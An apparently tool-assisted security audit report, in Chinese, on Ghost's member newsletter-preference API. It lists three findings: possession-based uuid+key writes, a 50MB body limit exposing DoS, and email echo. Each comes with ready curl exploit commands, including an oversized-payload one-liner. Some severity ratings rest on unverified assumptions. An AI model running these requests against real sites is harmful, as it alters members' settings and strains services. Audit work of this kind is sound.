# 接口审计报告

## 1. 审计入口
- 审计函数：`middleware.updateMemberNewsletters`
- 路由/URL：`PUT /members/api/member/newsletters`
- 文件位置：
  - [ghost/core/core/server/web/members/app.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/members/app.js):43
  - [ghost/core/core/server/services/members/middleware.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/members/middleware.js):272
- 认证要求：`authMemberByUuid`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 查询参数 | `uuid` | query string | string | 是 | 可选，若无则尝试 session |
| 查询参数 | `key` | query string | hmac string | 是 | 与 uuid 配套 |
| 请求体 | `newsletters` | JSON body | array | 是 | 更新订阅偏好 |
| 请求体 | `enable_comment_notifications` | JSON body | bool | 是 | 更新评论通知 |
| 成员 session | cookies | cookie | 是 | 也可认证 |

## 3. 数据流分析

1. 路由先经 `bodyParser.json({limit:'50mb'})`。
2. `authMemberByUuid` 允许 session 或 `uuid + key` 两种认证。
3. 控制器只 `pick` `newsletters` 和 `enable_comment_notifications`。
4. 调用 `membersService.api.members.update(data, {id: member.id})` 更新 member。
5. 返回更新后的 `uuid/email/name/newsletters/enable_comment_notifications/status`。

## 4. 漏洞列表

### 漏洞 1: `uuid + key` 持有式认证可直接修改 newsletter 偏好，属于真实写面风险
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  与读取接口不同，这里是直接写数据库的偏好修改面。只要泄露 `uuid + key`，攻击者就能在无 session 情况下替受害成员订阅、退订或关闭评论通知。
- 漏洞触发数据流：
  `uuid/key` -> `authMemberByUuid` -> `updateMemberNewsletters()` -> `members.update()`。
- 漏洞触发 URL 参数构造：
  ```http
  PUT /members/api/member/newsletters?uuid=UUID&key=HMAC HTTP/1.1
  Content-Type: application/json

  {"enable_comment_notifications":false,"newsletters":[]}
  ```
- 漏洞利用脚本或命令行：
  ```bash
  curl -s -X PUT 'https://target/members/api/member/newsletters?uuid=UUID&key=HMAC' \
    -H 'Content-Type: application/json' \
    --data '{"enable_comment_notifications":false,"newsletters":[]}'
  ```
- 影响：
  可直接篡改营销偏好和通知设置，影响合规、运营和用户体验。
- 利用前提：
  需要有效 `uuid + key` 或成员 session。
- 现有防护：
  需要通过 HMAC 验证。
- 绕过/失败原因分析：
  风险在于链接持有即授权本身。

### 漏洞 2: 50MB body 对小型偏好更新接口过大，存在应用层 DoS 面
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  与业务字段规模明显不匹配的 `50mb` JSON 上限会让攻击者以较低成本施压 body parser。
- 漏洞触发数据流：
  大 body -> `bodyParser.json({limit:'50mb'})` -> `updateMemberNewsletters()`。
- 漏洞触发 URL 参数构造：
  ```http
  PUT /members/api/member/newsletters
  {"newsletters":[],"padding":"AAAA...."}
  ```
- 漏洞利用脚本或命令行：
  ```bash
  perl -e 'print "{\"newsletters\":[],\"padding\":\"" . ("A"x18000000) . "\"}"' | \
  curl -s -X PUT 'https://target/members/api/member/newsletters?uuid=UUID&key=HMAC' \
    -H 'Content-Type: application/json' \
    --data-binary @-
  ```

### 漏洞 3: 写后回显邮箱与偏好，可作为 `uuid+key` 有效性的确认接口
- 结论：存在
- 漏洞等级：低
- 漏洞原理：
  一旦请求成功，接口会回显当前 member 的邮箱和修改后的偏好，使攻击者能把它当作验证 stolen link 是否可用的确认面。
- 漏洞触发数据流：
  update success -> response JSON -> email/newsletters/status。
- 漏洞触发 URL 参数构造：
  ```http
  PUT /members/api/member/newsletters?uuid=UUID&key=HMAC
  {"newsletters":[]}
  ```
- 漏洞利用脚本或命令行：
  ```bash
  curl -s -X PUT 'https://target/members/api/member/newsletters?uuid=UUID&key=HMAC' \
    -H 'Content-Type: application/json' \
    --data '{"newsletters":[]}'
  ```

## 5. 待验证点
- 需要确认邮件中的退订/偏好链接是否直接包含 `uuid + key`。
- 需要继续确认 `members.update()` 对 newsletters 数组的严格校验范围。

## 6. 结论
这是 members 侧最典型的“持有式链接写面”之一。相较 GET 版本，`PUT /members/api/member/newsletters` 的风险更高，因为它会直接改写成员营销偏好。
